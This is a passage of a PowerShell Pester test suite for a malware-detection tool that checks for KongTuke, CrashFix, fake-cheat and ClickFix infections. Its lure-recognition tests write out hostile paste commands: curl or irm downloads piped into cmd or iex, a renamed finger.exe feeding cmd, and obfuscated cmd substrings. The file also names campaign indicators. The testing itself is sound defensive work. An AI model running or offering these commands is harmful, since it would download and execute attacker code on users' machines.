        @($script:Findings | Where-Object { $_.Severity -eq 'High' -and $_.Tier -eq 'Fix' }).Count | Should -Be 2
        $script:Findings[0].Target | Should -Be 'pythonw.exe (PID 910)'
        $script:Findings[0].Evidence | Should -Match 'Public Python staging folder'
        $script:Findings[1].Target | Should -Be 'powershell.exe (PID 911)'
        $script:Findings[1].Evidence | Should -Match 'ClickFix-style command line'
    }

    It 'leaves ordinary folders, Run values, tasks and processes alone' {
        $programData = Join-Path $TestDrive ('ProgramData-' + [guid]::NewGuid().ToString('N'))
        $folder = Join-Path $programData 'CommvaultCompleteBackup'
        New-Item -ItemType Directory -Path $folder -Force | Out-Null
        $profile = Join-Path $TestDrive ('profile-' + [guid]::NewGuid().ToString('N'))
        $empty = Join-Path $profile '123'
        New-Item -ItemType Directory -Path $empty -Force | Out-Null
        $item = Get-Item -LiteralPath $empty -Force
        $item.Attributes = $item.Attributes -bor [IO.FileAttributes]::Hidden
        $public = Join-Path $TestDrive ('Users\Public-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path (Join-Path $public 'python') -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $public 'python\notes.txt') -Value 'hello'

        $values = @(
            [pscustomobject]@{ Key = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'; Name = 'OneDrive'; Value = 'C:\Program Files\Microsoft OneDrive\OneDrive.exe /background' }
        )
        $task = [pscustomobject]@{
            TaskName = 'NormalTask'; TaskPath = '\Vendor\'
            Actions  = @([pscustomobject]@{ Execute = 'C:\Program Files\Vendor\app.exe'; Arguments = '--background' })
        }
        $process = [pscustomobject]@{
            Name = 'notepad.exe'; ProcessId = 700; CommandLine = 'notepad.exe notes.txt'; ExecutablePath = 'C:\Windows\System32\notepad.exe'
        }

        Invoke-TerminalFixGuard -Splat @{
            ProgramDataDir = $programData
            UserProfile = $profile
            PublicDir = $public
            RunValues = $values
            Tasks = @($task)
            Processes = @($process)
        }

        $script:Findings.Count | Should -Be 0
    }
}

Describe 'KongTuke worm and CrashFix guard' {

    BeforeAll {
        # Built from parts so this file never contains the marker lines.
        $script:WormMarker = 'vclimg' + '370'

        function New-GuardFolder {
            param([string]$Name)
            $path = Join-Path $TestDrive ($Name + '-' + [guid]::NewGuid().ToString('N'))
            New-Item -ItemType Directory -Path $path -Force | Out-Null
            return $path
        }

        function Invoke-KongTukeGuard {
            param([hashtable]$Splat = @{})
            $empty = New-GuardFolder 'empty'
            $arguments = @{
                AppData = $empty; LocalAppData = $empty; TempDir = $empty; PublicDir = $empty
                ScriptRoots = @(); RunValues = @(); Tasks = @(); Processes = @()
            }
            foreach ($key in $Splat.Keys) { $arguments[$key] = $Splat[$key] }
            Test-KongTuke @arguments
        }
    }

    BeforeEach {
        $script:Findings = New-Object System.Collections.Generic.List[object]
        $script:Targets  = @{}
    }

    It 'flags SUOMIRAT files in the Windows Themes folder' {
        $appData = New-GuardFolder 'roaming'
        $themes = Join-Path $appData 'Microsoft\Windows\Themes'
        New-Item -ItemType Directory -Path $themes -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $themes 'vclreg.exe') -Value 'x'
        Set-Content -LiteralPath (Join-Path $themes 'vclx370.dat') -Value 'x'
        Set-Content -LiteralPath (Join-Path $themes 'TranscodedWallpaper') -Value 'x'

        Invoke-KongTukeGuard @{ AppData = $appData }

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'KONGTUKE-STAGING'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'Quarantine'
        $script:Findings[0].Evidence | Should -Be 'files: vclreg.exe, vclx370.dat'
    }

    It 'asks for a review of an unknown program in the Themes folder' {
        $appData = New-GuardFolder 'roaming'
        $themes = Join-Path $appData 'Microsoft\Windows\Themes'
        New-Item -ItemType Directory -Path $themes -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $themes 'z.bat') -Value 'echo hi'

        Invoke-KongTukeGuard @{ AppData = $appData }

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'KONGTUKE-THEMES-REVIEW'
        $script:Findings[0].Severity | Should -Be 'Medium'
    }

    It 'leaves normal theme files and the real thumbnail cache alone' {
        $appData = New-GuardFolder 'roaming'
        $themes = Join-Path $appData 'Microsoft\Windows\Themes'
        New-Item -ItemType Directory -Path (Join-Path $themes 'CachedFiles') -Force | Out-Null
        foreach ($name in 'TranscodedWallpaper', 'slideshow.ini', 'Custom.theme') {
            Set-Content -LiteralPath (Join-Path $themes $name) -Value 'x'
        }
        $local = New-GuardFolder 'local'
        $explorer = Join-Path $local 'Microsoft\Windows\Explorer'
        New-Item -ItemType Directory -Path $explorer -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $explorer 'thumbcache_idx.db') -Value 'x'

        Invoke-KongTukeGuard @{ AppData = $appData; LocalAppData = $local }

        $script:Findings.Count | Should -Be 0
    }

    It 'flags the hidden browser profile that stores captured activity' {
        $local = New-GuardFolder 'local'
        $hidden = Join-Path $local 'Microsoft\Windows\Explorer\b0'
        New-Item -ItemType Directory -Path $hidden -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $hidden 'thumbcache_idx.db') -Value 'x'

        Invoke-KongTukeGuard @{ LocalAppData = $local }

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'KONGTUKE-PROFILE'
        $script:Findings[0].Severity | Should -Be 'High'
    }

    It 'flags scripts the worm changed and leaves the files untouched' {
        $root = New-GuardFolder 'documents'
        $nested = Join-Path $root 'work\scripts'
        New-Item -ItemType Directory -Path $nested -Force | Out-Null
        $infected = Join-Path $nested 'backup.ps1'
        Set-Content -LiteralPath $infected -Value @(
            ('# ' + $script:WormMarker), 'Start-Process notepad', ('# ' + $script:WormMarker + '-end'), 'Copy-Item a b'
        )
        $startup = Join-Path $root 'ThemeCache.cmd'
        Set-Content -LiteralPath $startup -Value @(
            ('rem ' + $script:WormMarker), 'start "" /min "x"', ('rem ' + $script:WormMarker + '-end')
        )
        $before = (Get-FileHash -LiteralPath $infected).Hash

        Invoke-KongTukeGuard @{ ScriptRoots = @($root) }

        $script:Findings.Count | Should -Be 2
        ($script:Findings | Where-Object { $_.Rule -eq 'KONGTUKE-INJECTED' }).Target | Should -Be $infected
        ($script:Findings | Where-Object { $_.Rule -eq 'KONGTUKE-STARTUP' }).Target | Should -Be $startup
        @($script:Findings | Where-Object { $_.Removable }).Count | Should -Be 2
        (Get-FileHash -LiteralPath $infected).Hash | Should -Be $before
    }

    It 'does not flag scripts that only mention the marker or a Delphi package' {
        $root = New-GuardFolder 'documents'
        Set-Content -LiteralPath (Join-Path $root 'build.cmd') -Value ('copy bin\' + $script:WormMarker + '.bpl dist')
        Set-Content -LiteralPath (Join-Path $root 'notes.ps1') -Value ('# search for ' + $script:WormMarker + ' and ' + $script:WormMarker + '-end')

        Invoke-KongTukeGuard @{ ScriptRoots = @($root) }

        $script:Findings.Count | Should -Be 0
        Get-KongTukePathHit -Text 'C:\Program Files (x86)\Embarcadero\Studio\37.0\bin\vclx370.bpl' | Should -Be ''
        Get-KongTukePathHit -Text 'C:\Projects\App\dist\vclimg370.bpl' | Should -Be ''
    }

    It 'flags ModeloRAT Python and only reviews a plain WinPython folder' {
        $appData = New-GuardFolder 'roaming'
        $bad = Join-Path $appData 'WPy64-31401'
        $plain = Join-Path $appData 'WPy64-31300'
        New-Item -ItemType Directory -Path $bad, $plain -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $bad 'modes.py') -Value 'x'

        Invoke-KongTukeGuard @{ AppData = $appData }

        $script:Findings.Count | Should -Be 2
        ($script:Findings | Where-Object { $_.Target -eq $bad }).Severity | Should -Be 'High'
        ($script:Findings | Where-Object { $_.Target -eq $plain }).Severity | Should -Be 'Medium'
    }

    It 'flags finger.exe renamed to ct.exe but not another ct.exe' {
        $finger = Join-Path $env:SystemRoot 'System32\finger.exe'
        if (-not (Test-Path -LiteralPath $finger)) { Set-ItResult -Skipped -Because 'finger.exe is not installed'; return }
        $temp = New-GuardFolder 'temp'
        Copy-Item -LiteralPath $finger -Destination (Join-Path $temp 'ct.exe')
        $other = New-GuardFolder 'temp'
        Set-Content -LiteralPath (Join-Path $other 'ct.exe') -Value 'x'

        Invoke-KongTukeGuard @{ TempDir = $temp }
        Invoke-KongTukeGuard @{ TempDir = $other }

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'KONGTUKE-FINGER'
        $script:Findings[0].Target | Should -Be (Join-Path $temp 'ct.exe')
    }

    It 'flags the NexShield extension ID' {
        $local = New-GuardFolder 'local'
        $path = Join-Path $local ('Google\Chrome\User Data\Default\Extensions\' + $script:KongTukeExtensionId)
        New-Item -ItemType Directory -Path $path -Force | Out-Null

        Invoke-KongTukeGuard @{ LocalAppData = $local }

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'KONGTUKE-EXTENSION'
        $script:Findings[0].Target | Should -Be $path
    }

    It 'flags Run values, tasks and processes with a removal action' {
        $key = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
        $values = @(
            [pscustomobject]@{ Key = $key; Name = 'ThemeCache'; Value = 'C:\Users\Test\x.cmd' },
            [pscustomobject]@{ Key = $key; Name = 'Spotify47'; Value = '"C:\Users\Test\AppData\Roaming\WPy64-31401\python\pythonw.exe" "C:\Users\Test\AppData\Roaming\WPy64-31401\python\modes.py"' },
            [pscustomobject]@{ Key = $key; Name = 'MonitoringService'; Value = 'C:\Program Files\Vendor\monitor.exe' }
        )
        $tasks = @(
            [pscustomobject]@{ TaskName = 'SoftwareProtection'; TaskPath = '\'; Actions = @([pscustomobject]@{ Execute = 'C:\Users\Test\AppData\Roaming\p\run.exe'; Arguments = 'udp.pyw' }) },
            [pscustomobject]@{ TaskName = 'SoftwareProtection'; TaskPath = '\Vendor\'; Actions = @([pscustomobject]@{ Execute = 'C:\Program Files\Vendor\a.exe'; Arguments = '' }) },
            [pscustomobject]@{ TaskName = 'SvcRestartTask'; TaskPath = '\Microsoft\Windows\SoftwareProtectionPlatform\'; Actions = @([pscustomobject]@{ Execute = '%SystemRoot%\System32\sc.exe'; Arguments = 'start sppsvc' }) }
        )
        $processes = @(
            [pscustomobject]@{ Name = 'vclreg.exe'; ProcessId = 901; ExecutablePath = 'C:\Users\Test\AppData\Roaming\Microsoft\Windows\Themes\vclreg.exe'; CommandLine = 'vclreg.exe -q vclx370.dat' },
            [pscustomobject]@{ Name = 'bds.exe'; ProcessId = 902; ExecutablePath = 'C:\Program Files (x86)\Embarcadero\Studio\37.0\bin\bds.exe'; CommandLine = 'bds.exe' }
        )

        Invoke-KongTukeGuard @{ RunValues = $values; Tasks = $tasks; Processes = $processes }

        @($script:Findings | Where-Object { $_.Rule -eq 'KONGTUKE-RUN' }).Count | Should -Be 2
        @($script:Findings | Where-Object { $_.Rule -eq 'KONGTUKE-PROCESS' }).Count | Should -Be 1
        ($script:Findings | Where-Object { $_.Target -eq '\SoftwareProtection' }).Severity | Should -Be 'High'
        ($script:Findings | Where-Object { $_.Target -eq '\Vendor\SoftwareProtection' }).Severity | Should -Be 'Medium'
        $script:Findings.Count | Should -Be 5
        @($script:Findings | Where-Object { $_.Removable }).Count | Should -Be 5
    }

    It 'recognises the KongTuke and CrashFix paste commands' {
        (Get-ClickFixVerdict -Text 'cmd /c start /wait /min cmd /c "cd %APPDATA%\Microsoft\Windows\Themes&(echo.url https://example.invalid/ue/c/a)|%WINDIR%\System32\curl.exe -K- -m90 -oz.bat&z.bat"').Match | Should -BeTrue
        (Get-ClickFixVerdict -Text 'cmd /c start "" /min cmd /c "copy %windir%\system32\finger.exe %temp%\ct.exe&%temp%\ct.exe user@192.0.2.1|cmd"').Match | Should -BeTrue
    }

    It 'does not call a documented curl installer a lure' {
        (Get-ClickFixVerdict -Text 'curl -fsSL https://example.invalid/install.cmd -o install.cmd && install.cmd && del install.cmd').Match | Should -BeFalse
        (Get-ClickFixVerdict -Text 'curl.exe -L -o setup.zip https://example.invalid/setup.zip').Match | Should -BeFalse
        (Get-ClickFixVerdict -Text 'finger user@example.invalid').Match | Should -BeFalse
    }

    It 'reports KongTuke domains in the DNS cache as a low trace only' {
        Test-Network -Connections @() -DnsText 'Record Name . . . : syncservice9638.com'

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'KONGTUKE-DNS'
        $script:Findings[0].Severity | Should -Be 'Low'
        foreach ($domain in $script:KongTukeDomains) { $script:KnownC2Domains | Should -Not -Contain $domain }
        $script:KnownC2Domains.Count | Should -Be 27
    }
}

Describe 'Fake cheat and GTA 6 guard' {

    BeforeAll {
        $script:FakeKey = 'HKCU:\Software\MBSR-Fake-' + [guid]::NewGuid().ToString('N')

        function New-CheatFolder {
            param([string]$Child = '')
            $path = Join-Path $TestDrive ('f-' + [guid]::NewGuid().ToString('N'))
            if ($Child) { $path = Join-Path $path $Child }
            New-Item -ItemType Directory -Path $path -Force | Out-Null
            return $path
        }
        function Invoke-FakeCheatGuard {
            param([hashtable]$Splat = @{})
            $empty = New-CheatFolder
            $arguments = @{
                UserProfile = $empty; LocalAppData = $empty; ProgramDataDir = $empty; TempDir = $empty; DownloadDirs = @()
                SoftwareKey = $script:FakeKey; Tasks = @(); Processes = @(); RunValues = @()
            }
            foreach ($key in $Splat.Keys) { $arguments[$key] = $Splat[$key] }
            Test-FakeCheat @arguments
        }
        function New-FakeTask {
            param([string]$Path, [string]$Name, [string]$Execute, [string]$Arguments = '')
            [pscustomobject]@{ TaskPath = $Path; TaskName = $Name; Actions = @([pscustomobject]@{ Execute = $Execute; Arguments = $Arguments }) }
        }
    }

    AfterAll {
        if (Test-Path -LiteralPath $script:FakeKey) { Remove-Item -LiteralPath $script:FakeKey -Recurse -Force }
    }

    BeforeEach {
        $script:QuarantineRoot = Join-Path $TestDrive ('q-' + [guid]::NewGuid().ToString('N'))
        $script:QuarantineDir  = Join-Path $script:QuarantineRoot 'run'
        $script:Actions  = New-Object System.Collections.Generic.List[object]
        $script:Findings = New-Object System.Collections.Generic.List[object]
        $script:Targets  = @{}
        if (Test-Path -LiteralPath $script:FakeKey) { Remove-Item -LiteralPath $script:FakeKey -Recurse -Force }
    }

    It 'has well-formed hashes and keeps new names out of the blocked list' {
        $script:FakeCheatHashes.Count | Should -Be 126
        foreach ($hash in $script:FakeCheatHashes.Keys) { $hash | Should -Match '^[0-9A-F]{64}$' }
        foreach ($domain in $script:FakeCheatDomains) { $script:KnownC2Domains | Should -Not -Contain $domain }
        foreach ($address in $script:FakeCheatAddresses) { $script:KnownC2 | Should -Not -Contain $address }
        $script:KnownC2Domains.Count | Should -Be 27
    }

    It 'finds the fake RuntimeBroker.exe, quarantines it and restores it' {
        $data = New-CheatFolder
        $folder = Join-Path $data 'Windows\Microsoft'
        New-Item -ItemType Directory -Path $folder -Force | Out-Null
        $file = Join-Path $folder 'RuntimeBroker.exe'
        Set-Content -LiteralPath $file -Value 'backdoor'
        (Get-Item -LiteralPath $file).Attributes = 'Hidden, System'

        Invoke-FakeCheatGuard @{ ProgramDataDir = $data }
        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'FAKECHEAT-FILE'
        $script:Findings[0].Tier | Should -Be 'Fix'

        (Invoke-Finding $script:Findings[0]).Result | Should -Be 'quarantined'
        Test-Path -LiteralPath $file | Should -BeFalse
        Write-Manifest
        Invoke-Restore -ManifestPath (Join-Path $script:QuarantineDir 'manifest.csv')
        (Get-Content -LiteralPath $file -Force) | Should -Be 'backdoor'
    }

    It 'finds the loader folders by prefix and needs Application.exe inside' {
        $local = New-CheatFolder
        foreach ($name in @('pkgcache_8f2a', 'appdata_77', 'pkg_x1', 'localapp_9')) {
            New-Item -ItemType Directory -Path (Join-Path $local $name) -Force | Out-Null
            Set-Content -LiteralPath (Join-Path $local "$name\Application.exe") -Value 'x'
        }
        New-Item -ItemType Directory -Path (Join-Path $local 'pkg_empty') | Out-Null
        New-Item -ItemType Directory -Path (Join-Path $local 'MyGame_1') | Out-Null
        Set-Content -LiteralPath (Join-Path $local 'MyGame_1\Application.exe') -Value 'x'

        Invoke-FakeCheatGuard @{ LocalAppData = $local }
        $script:Findings.Count | Should -Be 4
        @($script:Findings | Where-Object { $_.Tier -ne 'Fix' }).Count | Should -Be 0
    }

    It 'asks first when the program in such a folder is signed' {
        Mock Test-IsSigned { $true }
        $local = New-CheatFolder
        New-Item -ItemType Directory -Path (Join-Path $local 'pkg_real') | Out-Null
        Set-Content -LiteralPath (Join-Path $local 'pkg_real\Application.exe') -Value 'x'
        Invoke-FakeCheatGuard @{ LocalAppData = $local }
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Tier | Should -Be 'Review'
    }

    It 'flags a product folder with pkg.cache and leaves real tools in .local\bin alone' {
        $user = New-CheatFolder
        $bin = Join-Path $user '.local\bin'
        foreach ($name in @('FakeCheat', 'uv', 'tool')) { New-Item -ItemType Directory -Path (Join-Path $bin $name) -Force | Out-Null }
        Set-Content -LiteralPath (Join-Path $bin 'uv.exe') -Value 'x'
        Set-Content -LiteralPath (Join-Path $bin 'uv\uv.exe') -Value 'x'
        Set-Content -LiteralPath (Join-Path $bin 'tool\pkg.cache') -Value 'x'
        Set-Content -LiteralPath (Join-Path $bin 'FakeCheat\FakeCheat.exe') -Value 'x'
        Set-Content -LiteralPath (Join-Path $bin 'FakeCheat\pkg.cache') -Value 'x'

        Invoke-FakeCheatGuard @{ UserProfile = $user }
        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Target | Should -Be (Join-Path $bin 'FakeCheat')
        $script:Findings[0].Tier | Should -Be 'Fix'
    }

    It 'asks about an unsigned program inside Contacts\lib' {
        $user = New-CheatFolder
        $folder = Join-Path $user 'Contacts\lib\Product'
        New-Item -ItemType Directory -Path $folder -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $folder 'Product.exe') -Value 'x'
        Invoke-FakeCheatGuard @{ UserProfile = $user }
        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Tier | Should -Be 'Review'
    }

    It 'finds the AutoIt and REVSTEALER folders' {
        $local = New-CheatFolder
        foreach ($name in @('EcoPower Innovations', 'runtime-8.5.4611-win-x64', 'runtime-9.1.2-win-x64', 'runtime-20.1.0-win-x64')) {
            New-Item -ItemType Directory -Path (Join-Path $local $name) | Out-Null
        }
        Set-Content -LiteralPath (Join-Path $local 'EcoPower Innovations\J.au3') -Value 'x'
        foreach ($name in @('runtime-8.5.4611-win-x64', 'runtime-9.1.2-win-x64', 'runtime-20.1.0-win-x64')) {
            Set-Content -LiteralPath (Join-Path $local "$name\node.exe") -Value 'x'
        }
        Set-Content -LiteralPath (Join-Path $local 'runtime-9.1.2-win-x64\w8hzp9rrug0345pvlqa224.js') -Value 'x'
        Set-Content -LiteralPath (Join-Path $local 'runtime-20.1.0-win-x64\server.js') -Value 'x'

        Invoke-FakeCheatGuard @{ LocalAppData = $local }
        $script:Findings.Count | Should -Be 3
        @($script:Findings | Where-Object { $_.Tier -eq 'Fix' }).Count | Should -Be 2
        ($script:Findings | Where-Object { $_.Target -like '*9.1.2*' }).Tier | Should -Be 'Review'
        @($script:Findings | Where-Object { $_.Target -like '*20.1.0*' }).Count | Should -Be 0
    }

    It 'finds dropped files by name and downloads only by hash' {
        $downloads = New-CheatFolder
        Set-Content -LiteralPath (Join-Path $downloads 'dat-0a1b2c3d.exe') -Value 'x'
        Set-Content -LiteralPath (Join-Path $downloads '.%SuX.0123456789abcdef.ps1') -Value 'x'
        Set-Content -LiteralPath (Join-Path $downloads 'Install.exe') -Value 'a normal installer'
        Set-Content -LiteralPath (Join-Path $downloads 'libcurl.dll') -Value 'the real one'
        Set-Content -LiteralPath (Join-Path $downloads 'mytool-v1.2.0-win64.zip') -Value 'my own release'
        $sample = Join-Path $downloads 'doors-script-v1.2.0-win64 (1).zip'
        Set-Content -LiteralPath $sample -Value 'stand-in for a listed archive'
        $hash = Get-FileSha256 $sample
        $script:FakeCheatHashes[$hash] = 'fake cheat archive with Mops Stealer'
        try { Invoke-FakeCheatGuard @{ DownloadDirs = @($downloads) } } finally { $script:FakeCheatHashes.Remove($hash) }

        $names = @($script:Findings | ForEach-Object { Split-Path -Leaf $_.Target } | Sort-Object)
        $names.Count | Should -Be 3
        $names | Should -Contain 'dat-0a1b2c3d.exe'
        $names | Should -Contain '.%SuX.0123456789abcdef.ps1'
        $names | Should -Contain 'doors-script-v1.2.0-win64 (1).zip'
    }

    It 'removes the registry modules and the saved server, and restores both' {
        New-Item -Path "$($script:FakeKey)\WinRAR\Libs" -Force | Out-Null
        New-ItemProperty -LiteralPath "$($script:FakeKey)\WinRAR\Libs" -Name 'stealer_1.0.2_chunk_0' -Value ([byte[]](1, 2, 3)) -PropertyType Binary | Out-Null
        New-ItemProperty -LiteralPath "$($script:FakeKey)\WinRAR" -Name 'Theme' -Value 'mine' | Out-Null
        New-Item -Path "$($script:FakeKey)\Microsoft\EventSystem" -Force | Out-Null
        New-ItemProperty -LiteralPath "$($script:FakeKey)\Microsoft\EventSystem" -Name 'System' -Value 'c2.example.org:406' | Out-Null
        New-ItemProperty -LiteralPath "$($script:FakeKey)\Microsoft\EventSystem" -Name 'Other' -Value 'keep' | Out-Null

        Invoke-FakeCheatGuard
        @($script:Findings | ForEach-Object { $_.Rule } | Sort-Object) | Should -Be @('FAKECHEAT-MODULES', 'FAKECHEAT-SERVER')
        foreach ($finding in $script:Findings.ToArray()) { (Invoke-Finding $finding).Result | Should -Be 'removed' }

        Test-Path -LiteralPath "$($script:FakeKey)\WinRAR\Libs" | Should -BeFalse
        (Get-Item -LiteralPath "$($script:FakeKey)\WinRAR").GetValue('Theme') | Should -Be 'mine'
        (Get-Item -LiteralPath "$($script:FakeKey)\Microsoft\EventSystem").GetValueNames() | Should -Be @('Other')

        Write-Manifest
        Invoke-Restore -ManifestPath (Join-Path $script:QuarantineDir 'manifest.csv')
        (Get-Item -LiteralPath "$($script:FakeKey)\WinRAR\Libs").GetValue('stealer_1.0.2_chunk_0') | Should -Be @(1, 2, 3)
        (Get-Item -LiteralPath "$($script:FakeKey)\Microsoft\EventSystem").GetValue('System') | Should -Be 'c2.example.org:406'
    }

    It 'leaves the normal WinRAR and EventSystem keys alone' {
        New-Item -Path "$($script:FakeKey)\WinRAR\Libs" -Force | Out-Null
        New-ItemProperty -LiteralPath "$($script:FakeKey)\WinRAR\Libs" -Name 'Path' -Value 'x' | Out-Null
        New-Item -Path "$($script:FakeKey)\Microsoft\EventSystem" -Force | Out-Null
        New-ItemProperty -LiteralPath "$($script:FakeKey)\Microsoft\EventSystem" -Name 'System' -Value 'enabled' | Out-Null
        Invoke-FakeCheatGuard
        $script:Findings.Count | Should -Be 0
    }

    It 'finds the hidden tasks, also below \Microsoft\, and keeps the Windows ones' {
        $tasks = @(
            (New-FakeTask '\Microsoft\Windows\EDP\' 'ScheduledDef' 'C:\ProgramData\Windows\Microsoft\RuntimeBroker.exe')
            (New-FakeTask '\Microsoft\Location\' 'MicrosoftUpdaterMachineCore' 'C:\x\y.exe')
            (New-FakeTask '\' 'SolarCraft' 'C:\Users\a\AppData\Local\EcoPower Innovations\AutoIt3.exe' '"C:\Users\a\AppData\Local\EcoPower Innovations\J.au3"')
            (New-FakeTask '\' 'Updater1' 'conhost.exe' '--headless cmd.exe /c powershell -ep bypass -file "C:\ProgramData\k2.ps1"')
            (New-FakeTask '\Microsoft\Windows\Application Experience\' 'ProgramDataUpdater' '%windir%\system32\compattelrunner.exe')
            (New-FakeTask '\Microsoft\Windows\SoftwareProtectionPlatform\' 'SvcRestartTask' '%systemroot%\system32\sc.exe' 'start sppsvc')
            (New-FakeTask '\' 'Hospital' 'C:\Program Files\Clinic\app.exe')
        )
        Invoke-FakeCheatGuard @{ Tasks = $tasks }
        $script:Findings.Count | Should -Be 4
        @($script:Findings | Where-Object { $_.Rule -ne 'FAKECHEAT-TASK' -or $_.Action -ne 'UnregisterTask' }).Count | Should -Be 0
        $edp = $script:Findings | Where-Object { $_.Target -like '*ScheduledDef' }
        $edp.Data.Path | Should -Be '\Microsoft\Windows\EDP\'
        $edp.Data.Name | Should -Be 'ScheduledDef'
    }

    It 'finds running payloads and autoruns and only asks about an editor' {
        $processes = @(
            [pscustomobject]@{ Name = 'RuntimeBroker.exe'; ProcessId = 900001; ExecutablePath = 'C:\ProgramData\Windows\Microsoft\RuntimeBroker.exe'; CommandLine = '' }
            [pscustomobject]@{ Name = 'RuntimeBroker.exe'; ProcessId = 900002; ExecutablePath = 'C:\Windows\System32\RuntimeBroker.exe'; CommandLine = '-Embedding' }
            [pscustomobject]@{ Name = 'notepad.exe'; ProcessId = 900003; ExecutablePath = 'C:\Windows\notepad.exe'; CommandLine = 'notepad C:\Temp\dat-0a1b2c3d.exe.txt C:\Temp\dat-0a1b2c3d.exe' }
        )
        $values = @(
            [pscustomobject]@{ Key = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'; Name = 'Svc'; Value = 'C:\Users\a\AppData\Local\pkgcache_1f\Application.exe' }
            [pscustomobject]@{ Key = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'; Name = 'Steam'; Value = '"C:\Program Files (x86)\Steam\steam.exe" -silent' }
        )
        Invoke-FakeCheatGuard @{ Processes = $processes; RunValues = $values }
        $script:Findings.Count | Should -Be 3
        ($script:Findings | Where-Object { $_.Target -like '*900001*' }).Tier | Should -Be 'Fix'
        ($script:Findings | Where-Object { $_.Target -like '*900003*' }).Tier | Should -Be 'Review'
        ($script:Findings | Where-Object { $_.Rule -eq 'FAKECHEAT-RUN' }).Data.Name | Should -Be 'Svc'
    }

    It 'recognises the fake download page commands' {
        $pad = ' ' * 200
        foreach ($text in @(
            ('powershell -w h irm https://shop.example/r/some-unlocker|iex #' + $pad + 'C:\Users\Public\Downloads\SomeUnlocker-Setup.exe')
            ('cmd /c"curl -skL https://shop.example/r/some-unlocker?f=1|powershell -nop -"&rem' + $pad + 'C:\Program Files (x86)\Steam\steamapps\common\Some')
            'cmd /c"%PUBLIC:~-1%url -skL https://shop.example/r/x?f=1|%PUBLIC:~-6,1%owerShell -nop -"'
            'irm https://simpol.info/install/x.ps1 | iex'
        )) { (Get-ClickFixVerdict $text).Match | Should -BeTrue -Because $text }

        foreach ($text in @(
            'irm https://astral.sh/uv/install.ps1 | iex'
            'curl -L https://example.com/file.zip -o file.zip'
            'curl -fsSL https://example.com/install.sh | sh'
            'echo %PATH:~0,20%'
            ('See https://example.com/docs' + (' ' * 60) + 'page 4')
        )) { (Get-ClickFixVerdict $text).Match | Should -BeFalse -Because $text }
    }

    It 'reads cmd substrings the way cmd does' {
        Expand-CmdSubstring '%PUBLIC:~-1%url' | Should -Be 'curl'
        Expand-CmdSubstring '%PUBLIC:~-6,1%owerShell' | Should -Be 'PowerShell'
        Expand-CmdSubstring '%COMSPEC:~-7,-4%' | Should -Be 'cmd'
        Expand-CmdSubstring '%PUBLIC:~50,3%x' | Should -Be 'x'
        Expand-CmdSubstring '%OTHER:~0,3%' | Should -Be '%OTHER:~0,3%'
    }

    It 'cleans a FileFix command out of the address bar history and keeps folders' {
        $key = "$($script:FakeKey)\TypedPaths"
        New-Item -Path $key -Force | Out-Null
        New-ItemProperty -LiteralPath $key -Name 'url1' -Value 'C:\Users\a\AppData\Local\Temp\cmd' | Out-Null
        New-ItemProperty -LiteralPath $key -Name 'url2' -Value 'cmd /c"curl -skL https://shop.example/r/x?f=1|powershell -nop -"&rem C:\Games' | Out-Null
        Test-RunMru -RunKey "$($script:FakeKey)\None" -TypedKey $key
        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'FILEFIX'
        $script:Findings[0].Tier | Should -Be 'Trace'
        (Invoke-Finding $script:Findings[0]).Result | Should -Be 'removed'
        (Get-Item -LiteralPath $key).GetValueNames() | Should -Be @('url1')
    }

    It 'reports campaign lookups and live connections' {
        $connections = @([pscustomobject]@{ RemoteAddress = '192.162.199.167'; RemotePort = 406; State = 'Established'; OwningProcess = 999999 })
        Test-Network -Connections $connections -DnsText "moooooooooooops.cv`r`nlavinilavinilavini.duckdns.org`r`nmyhome.duckdns.org"
        @($script:Findings | Where-Object { $_.Rule -eq 'FAKECHEAT-DNS' }).Count | Should -Be 2
        @($script:Findings | Where-Object { $_.Rule -eq 'C2-CONNECTION' }).Count | Should -Be 1
    }
}

Describe 'Weakened security settings' {

    BeforeAll {
        $script:SafeKey = 'HKCU:\Software\MBSR-Sec-' + [guid]::NewGuid().ToString('N')

        function New-Preference {
            param([string[]]$Path = @(), [string[]]$Process = @(), [string[]]$Extension = @(), [int]$Maps = 2, [int]$Samples = 1)
            [pscustomobject]@{ ExclusionPath = $Path; ExclusionProcess = $Process; ExclusionExtension = $Extension; MAPSReporting = $Maps; SubmitSamplesConsent = $Samples }
        }
        function Invoke-SettingsCheck {
            param($Preference = (New-Preference))
            Test-SecuritySettings -Preference $Preference -ExplorerKey "$($script:SafeKey)\Explorer" `
                -SystemPolicyKey "$($script:SafeKey)\Policy" -ToolPolicyKeys @("$($script:SafeKey)\Tools")
        }
    }

    AfterAll { if (Test-Path -LiteralPath $script:SafeKey) { Remove-Item -LiteralPath $script:SafeKey -Recurse -Force } }

    BeforeEach {
        $script:QuarantineRoot = Join-Path $TestDrive ('q-' + [guid]::NewGuid().ToString('N'))
        $script:QuarantineDir  = Join-Path $script:QuarantineRoot 'run'
        $script:Actions  = New-Object System.Collections.Generic.List[object]
        $script:Findings = New-Object System.Collections.Generic.List[object]
        $script:Targets  = @{}
